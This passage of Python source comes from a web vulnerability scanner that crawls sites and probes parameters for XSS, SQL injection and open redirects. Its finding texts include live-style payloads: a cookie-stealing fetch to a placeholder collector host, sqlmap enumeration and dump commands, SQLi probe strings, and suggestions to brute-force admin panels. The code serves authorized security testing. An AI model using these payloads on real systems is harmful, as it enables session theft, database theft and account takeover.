            if final_url.split("?")[0] != key.split("?")[0] and title:
                pages[final_url] = r
            # comments
            for c in re.findall(r"<!--([\s\S]{1,800}?)-->", html):
                if COMMENT_HINTS.search(c) and len(c.strip()) > 4:
                    comments.append(c.strip()[:200])
            # links
            for a in soup.find_all(["a", "area", "link"], href=True):
                href = a.get("href", "").strip()
                if not href or href.startswith(("mailto:", "tel:", "javascript:", "#")):
                    continue
                full = urljoin(final_url, href)
                if self.same_host(full):
                    if not re.search(r"\.(?:css|png|jpg|jpeg|gif|svg|ico|woff2?|ttf|eot|webp|mp4|pdf)(?:$|\?)", full, re.I):
                        if full not in seen and len(queue) < 120:
                            queue.append(full)
                        if "?" in full:
                            self.param_urls.append(full)
                if APP_EXT_RE.search(full):
                    app_links.append(full)
            # scripts
            for s in soup.find_all("script", src=True):
                full = urljoin(final_url, s.get("src", "").strip())
                if self.same_host(full) and full not in js_urls:
                    js_urls.append(full)
            # forms
            for f in soup.find_all("form"):
                action = urljoin(final_url, f.get("action") or final_url)
                method = (f.get("method") or "get").lower()
                inputs = []
                csrf = False
                for inp in f.find_all(["input", "textarea", "select"]):
                    nm = inp.get("name") or ""
                    tp = (inp.get("type") or "text").lower()
                    if not nm:
                        continue
                    inputs.append((nm, tp))
                    if tp == "hidden" and re.search(r"(?i)(csrf|token|authenticity|_token|nonce)", nm):
                        csrf = True
                forms.append({"page": final_url, "action": action, "method": method, "inputs": inputs, "csrf": csrf})
                if method == "get" and action:
                    names = [nm for nm, _ in inputs]
                    if names and "?" not in action and self.same_host(action):
                        self.param_urls.append(action + "?" + urlencode({n: "1" for n in names}))
            # app links inside inline scripts
            for m in re.finditer(r"(?i)[\"'\(]([^\"'\)\s]+\.(?:apk|xapk|apks|exe|msi|dmg|ipa|deb|rpm|jar))[\"'\?]", html):
                full = urljoin(final_url, m.group(1))
                if self.same_host(full):
                    app_links.append(full)

        # pages could not load
        if not pages:
            self.log("[!] Could not load the home page.\n")
        return pages, forms, js_urls, app_links, comments

    def analyze_js(self, js_urls, max_js):
        for jurl in js_urls[:max_js]:
            if self.cancelled():
                return
            r = self.get(jurl)
            if r is None or r.status_code != 200 or not r.text:
                continue
            text = r.text[:1_500_000]
            self.log(f"[*] JavaScript {jurl} ({len(text)} chars)\n")
            for s in secrets.scan_secrets(text):
                self.add(title=f"Hardcoded {s['title']} in client-side JavaScript", severity=s["severity"],
                         category="Hardcoded Secrets", cwe=s["cwe"], location=jurl,
                         description=s["description"], evidence="Values (masked): " + ", ".join(s["samples"]),
                         how_to_use=f"View the code: curl {jurl} | grep -n '<value>'. Confirm the scope of the key against the service (authorized test only). Browser JavaScript is public: every visitor can read this value.",
                         impact="Anyone can extract this key from the public site and use it against the linked service (cloud resources, payments, maps, messaging).",
                         remediation=s["remediation"])
            hard = sorted(set(m.group(0)[:160] for m in JS_SECRET_KEYS.finditer(text)))
            if hard:
                self.add(title="Hardcoded credential-like values in client-side JavaScript", severity="medium",
                         category="Hardcoded Secrets", cwe="CWE-798", location=jurl,
                         description="The JavaScript contains variable names like apiKey/secret/token/password assigned to literal strings. Anyone can read them.",
                         evidence="\n".join(hard[:8]),
                         how_to_use=f"Download the file (curl {jurl}) and search for the variable names shown above. Use browser DevTools -> Sources to read the value. Then check whether the value works against the backend or third-party API within scope.",
                         impact="An attacker can call the private API or service with the leaked credential (data access, abuse, billing).",
                         remediation="Never ship secrets in client code. Move the call to your backend and use short-lived, user-scoped tokens.")
            eps = sorted(set(JS_ENDPOINT_RE.findall(text)))
            if eps:
                self.log(f"[*] API endpoints found in {jurl}: {', '.join(eps[:12])}\n")

    def check_comments(self, comments, url):
        if not comments:
            return
        uniq = list(dict.fromkeys(comments))[:8]
        self.add(title="Sensitive hints in HTML comments", severity="low", category="Information Disclosure",
                 cwe="CWE-615", location=url,
                 description="HTML comments left in the page mention sensitive keywords (password, debug, todo, admin, backup, secret...). Comments often leak internal paths, logic and credentials.",
                 evidence="\n".join("<!-- " + c + " -->" for c in uniq)[:1500],
                 how_to_use="View page source (Ctrl+U), read the comments and follow every hint: try the mentioned paths/parameters, check for debug endpoints (?debug=1, /debug) and look at the code near the hint.",
                 impact="An attacker learns internal details that help find hidden functionality and vulnerabilities.",
                 remediation="Remove developer comments from production templates and render them only in development builds.")

    def check_forms(self, forms):
        reported_csrf = 0
        for f in forms:
            pw = [nm for nm, tp in f["inputs"] if tp == "password"]
            if not pw:
                continue
            page = f["page"]
            if page.startswith("http://"):
                self.add(title="Login form served over plain HTTP", severity="high", category="Network Security",
                         cwe="CWE-319", location=page,
                         description="A password form is served over unencrypted HTTP. Credentials travel in clear text.",
                         evidence=f"Form action: {f['action']} (page {page} uses http://)",
                         how_to_use=f"On a network you control, intercept the form submission with Wireshark (filter: http.request.method == POST) or mitmproxy while you submit a test account. The username and password are readable in the request body.",
                         impact="An attacker on the same network (public Wi-Fi, ISP, compromised router) can capture user passwords and take over accounts.",
                         remediation="Serve the login page and all forms over HTTPS only and redirect HTTP to HTTPS.")
            if not f["csrf"] and reported_csrf < 3:
                reported_csrf += 1
                self.add(title="Login form has no anti-CSRF token", severity="low", category="Web Application",
                         cwe="CWE-352", location=f["action"],
                         description="The password form does not contain a hidden anti-CSRF token. Depending on SameSite cookie settings, another site may submit the form on behalf of a logged-in user (login CSRF / forced actions).",
                         evidence=f"Form action: {f['action']} method={f['method']} fields: {', '.join(nm for nm, _ in f['inputs'])[:200]}",
                         how_to_use=f"Build a test HTML page on your own server that auto-submits a form to {f['action']} with your test values and open it while logged in. If the request is accepted without a token, CSRF is possible; test the same on any state-changing forms (change email/password, transfer).",
                         impact="An attacker can trick a logged-in user into submitting actions they did not intend (for example logging them into the attacker's account, or changing settings).",
                         remediation="Add a per-session CSRF token validated on POST, and set session cookies with SameSite=Lax/Strict.")

    def check_params(self, pages, limit):
        """XSS / SQLi / open-redirect probes on GET parameters found during crawl."""
        self.param_urls = list(dict.fromkeys(self.param_urls))
        probed = 0
        seen_pairs = set()
        for url in self.param_urls:
            if probed >= limit or self.cancelled():
                break
            parts = urlparse(url)
            qs = parse_qsl(parts.query, keep_blank_values=True)
            base_body = ""
            base_r = pages.get(url)
            if base_r is not None:
                base_body = base_r.text[:300000]
            for name, value in qs:
                if probed >= limit or self.cancelled():
                    break
                pk = (parts.path, name)
                if pk in seen_pairs:
                    continue
                seen_pairs.add(pk)
                probed += 1
                xss_payload = "hsprobe'\"><svg/onload=hs7>"
                r = self.get(_replace_param(url, name, xss_payload))
                if r is not None and r.status_code < 500:
                    if "hsprobe'\"><svg/onload=hs7>" in r.text or "hsprobe'&quot;&gt;&lt;svg/onload=hs7&gt;" in r.text:
                        reflected_raw = "hsprobe'\"><svg/onload=hs7>" in r.text
                        if reflected_raw:
                            self.add(title=f"Reflected Cross-Site Scripting (XSS) in parameter '{name}'", severity="high",
                                     category="Web Application", cwe="CWE-79", location=url,
                                     description=f"The parameter '{name}' is echoed back into the HTML page without encoding. Special characters (< > \" ') are not escaped, so injected markup executes in the victim's browser.",
                                     evidence=f"Payload: {xss_payload}\nRequest: {_replace_param(url, name, xss_payload)}\nThe exact payload string appears in the HTML response body unescaped.",
                                     how_to_use=f"1) Open this URL in a browser while logged in (authorized test): {_replace_param(url, name, chr(34) + '><script>alert(document.domain)</script>')}\n2) If alert fires, replace the payload with one that steals the session or performs an action: <script>fetch('https://your-collector/?c='+document.cookie)</script>\n3) For a real impact check, test whether the cookie is HttpOnly (see the cookie finding) and whether a victim can be tricked into clicking a crafted link (phishing, chat message).",
                                     impact="An attacker can run JavaScript in the victim's session: steal non-HttpOnly cookies and tokens, read private pages, perform actions as the user (account takeover), or show a fake login form to capture the password.",
                                     remediation="Encode all output by context (HTML, attribute, JS, URL), use framework auto-escaping, validate input, and add a strict Content-Security-Policy as defense in depth.")
                # SQLi error-based
                sql_val = (value or "1") + "'"
                r2 = self.get(_replace_param(url, name, sql_val))
                if r2 is not None and r2.status_code < 500:
                    m = SQL_ERR_RE.search(r2.text[:300000])
                    if m and m.group(0) not in base_body:
                        self.add(title=f"SQL injection (error-based) in parameter '{name}'", severity="high",
                                 category="Web Application", cwe="CWE-89", location=url,
                                 description=f"Adding a single quote to '{name}' makes the database return an SQL error. The input is concatenated into an SQL query, so an attacker can change the query logic.",
                                 evidence=f"Payload: {sql_val}\nRequest: {_replace_param(url, name, sql_val)}\nSQL error text in response: {m.group(0)}",
                                 how_to_use=f"1) Confirm with HOMAND SQLMap: sqlmap -u \"{url}\" -p {name} --batch --level 1 --risk 1 --dbs\n2) If a database is listed, continue in the same tool: --schema / --tables -D <db> (then --dump only for data needed to prove impact, within scope and rules of engagement).\n3) Test manually: {_replace_param(url, name, value + chr(39) + ' AND 1=1-- -')} vs {_replace_param(url, name, value + chr(39) + ' AND 1=2-- -')} and compare the responses.",
                                 impact="An attacker can read the whole database (password hashes, personal data), often bypass authentication (login as admin) and in some databases read files or run commands.",
                                 remediation="Use parameterized queries / prepared statements everywhere, never build SQL with string concatenation, restrict database user rights and add input validation. Deploy a WAF as an extra layer.")
                # open redirect
                if name.lower() in REDIRECT_PARAMS:
                    target = "https://homand.invalid/redirect-check"
                    r3 = self.get(_replace_param(url, name, target), follow_redirects=False)
                    if r3 is not None:
                        loc = r3.headers.get("location", "")
                        if "homand.invalid" in loc or ("homand.invalid" in r3.text[:5000] and r3.status_code in (301, 302, 303, 307, 308)):
                            self.add(title=f"Open redirect in parameter '{name}'", severity="medium", category="Web Application",
                                     cwe="CWE-601", location=url,
                                     description=f"The parameter '{name}' controls where the user is redirected, without validating that the destination is on this site.",
                                     evidence=f"Request: {_replace_param(url, name, target)}\nLocation: {loc or '(reflected in body)'}",
                                     how_to_use=f"Open this URL in a browser: {_replace_param(url, name, 'https://example.org')} — it lands on example.org. In phishing, attackers send a link that starts with the trusted domain (target) and ends on a fake login page; also useful to steal OAuth tokens when the parameter is a redirect_uri.",
                                     impact="Attackers make phishing links and OAuth flows look trusted (the link starts with the real domain), which raises the success rate of credential theft.",
                                     remediation="Allow only relative paths or a fixed allow-list of destinations; reject any external URL.")
        self.log(f"[*] Parameter probes done: {probed} URL parameter(s) tested.\n")

    def analyze_apps(self, app_links, pages):
        links = list(dict.fromkeys(app_links))
        # also probe a few common download paths for app files
        base = self.base
        for p in ("/download", "/downloads", "/apps", "/app", "/releases"):
            if len(links) >= 8 or self.cancelled():
                break
            r = self.get(base + p)
            if r is None or r.status_code != 200:
                continue
            for m in re.finditer(r"(?i)href=[\"']([^\"']+\.(?:apk|xapk|apks|exe|msi|dmg|ipa|deb|rpm|jar))[\"']", r.text[:500000]):
                full = urljoin(str(r.url), m.group(1))
                if self.same_host(full) and full not in links:
                    links.append(full)
        if not links:
            self.log("[*] No downloadable app packages (.apk/.exe/...) found on the site.\n")
            return
        self.log(f"[+] Found {len(links)} downloadable app package(s):\n")
        for u in links[:12]:
            self.log(f"    - {u}\n")
        for u in links[:6]:
            name = unquote_path(u)
            self.add(title=f"Downloadable application package: {name}", severity="info", category="Application Discovery",
                     cwe="", location=u,
                     description=f"The website offers a downloadable app package ({name}). App packages run on users' devices and can contain secrets, insecure settings and vulnerable components.",
                     evidence=f"App link: {u}",
                     how_to_use=f"Analyze it with the HOMAND appscan tool: tool=appscan, url={u}. It checks the Android manifest/PE headers, hardcoded secrets, exported components, cleartext URLs and more.",
                     impact="If the app has weaknesses (hardcoded keys, debuggable flag, exported components, missing hardening), an attacker who downloads the same file can abuse them against the service and its users.",
                     remediation="Analyze every release with appscan and fix reported findings before publishing.")
        if not self.download_apps:
            self.log("[*] download_apps is off - skipping download/analysis. Use the appscan tool on an app URL to analyze it.\n")
            return
        for u in links[:4]:
            if self.cancelled():
                break
            self.log(f"\n[*] Downloading and analyzing app: {u}\n")
            path, err = appscan_tool.download(self.jid, self.job, self.tasks, u, max_mb=60)
            if path is None:
                self.log(f"[!] Could not download {u}: {err}\n")
                continue
            try:
                appscan_tool.analyze_file(self.jid, self.job, self.tasks, path, target=u, tool="webhunt")
            except Exception as e:  # noqa
                self.log(f"[!] App analysis failed for {u}: {e}\n")

    # ------------------------------------------------------------ main
    def execute(self):
        self.log(f"[*] WebHunt start: {self.url} (depth={self.depth}, download_apps={self.download_apps})\n")
        r = self.get(self.url)
        if r is None:
            self.log("[!] Could not reach the target URL.\n")
            return
        final_url = str(r.url)
        self.url = final_url
        self.base = _base_target(final_url)
        self.host = urlparse(final_url).netloc.lower()
        self.log(f"[+] HTTP {r.status_code} from {final_url}\n")
        self.check_headers(final_url, r)
        self.check_tls(final_url, r)
        self.check_exposed(self.base)
        self.check_robots(self.base)
        self.check_cors(final_url)
        self.check_methods(final_url)

        depth = self.depth
        max_pages = {"light": 1, "normal": 8, "deep": 20}.get(depth, 8)
        max_js = {"light": 0, "normal": 4, "deep": 8}.get(depth, 4)
        probe_limit = {"light": 0, "normal": 8, "deep": 16}.get(depth, 8)

        pages, forms, js_urls, app_links, comments = self.crawl(final_url, max_pages)
        for purl, presp in list(pages.items())[1:max_pages + 2]:
            if presp.status_code == 200 and purl.split("?")[0] != final_url.split("?")[0] and "?" not in purl:
                self.check_headers(purl, presp)
        self.check_comments(comments, final_url)
        self.check_forms(forms)
        self.analyze_js(js_urls, max_js)
        self.check_params(pages, probe_limit)
        if depth != "light" and not self.cancelled():
            for path in ADMIN_PATHS:
                if self.cancelled():
                    break
                ur = self.get(self.base + path)
                if ur is not None and ur.status_code == 200 and "html" in ur.headers.get("content-type", "").lower() and LOGIN_HINTS.search(ur.text[:20000]):
                    if re.search(r"(?i)(type\s*=\s*[\"']password[\"'])", ur.text[:20000]):
                        self.add(title="Exposed administration / login panel", severity="info", category="Information Disclosure",
                                 cwe="CWE-200", location=self.base + path,
                                 description="A login or admin panel is reachable from the Internet. Exposed panels are prime targets for credential attacks and known CMS vulnerabilities.",
                                 evidence=f"GET {self.base + path} -> 200, contains a password field",
                                 how_to_use=f"Open {self.base + path}. Check the software/version, test weak/default credentials only if authorized (HOMAND hydra tool with a form target), and check for known exploits (searchsploit). Enable rate limiting/lockout checks too.",
                                 impact="Attackers can brute-force or exploit the panel to get administrative access.",
                                 remediation="Restrict the panel by IP/VPN, require strong MFA, add rate limiting and lockout, and keep the software updated.")
                    break
        self.analyze_apps(app_links, pages)
        self.client.close()
        self.log(f"\n[*] WebHunt finished: {self.requests} request(s), {len(self.found)} finding(s).\n")
        if self.found:
            by_sev = {}
            for f in self.found:
                by_sev[f["severity"]] = by_sev.get(f["severity"], 0) + 1
            self.log("[*] Findings by severity: " + ", ".join(f"{k}={v}" for k, v in by_sev.items()) + "\n")
            for f in self.found:
                self.log(f"    [{f['severity'].upper():8}] #{f.get('id')} {f['title']} @ {f['location']}\n")

def unquote_path(url):
    try:
        name = Path(urlparse(url).path).name
        return unquote(name) or url
    except Exception:  # noqa
        return url


def available():
    return True


def run(jid, job, tasks, params):
    url = _norm_url(params.get("url") or params.get("target") or "")
    if not url:
        tasks.log(jid, "[!] No URL given. Set the 'url' parameter, for example https://your-site.example\n")
        return
    depth = str(params.get("depth") or "normal").lower()
    if depth not in ("light", "normal", "deep"):
        depth = "normal"
    download_apps = _truthy(params.get("download_apps"))
    hunt = Hunt(jid, job, tasks, url, depth, download_apps)
    try:
        hunt.execute()
    except Exception as e:  # noqa
        tasks.log(jid, f"\n[!] WebHunt error: {e}\n")
    finally:
        try:
            hunt.client.close()
        except Exception:  # noqa
            pass
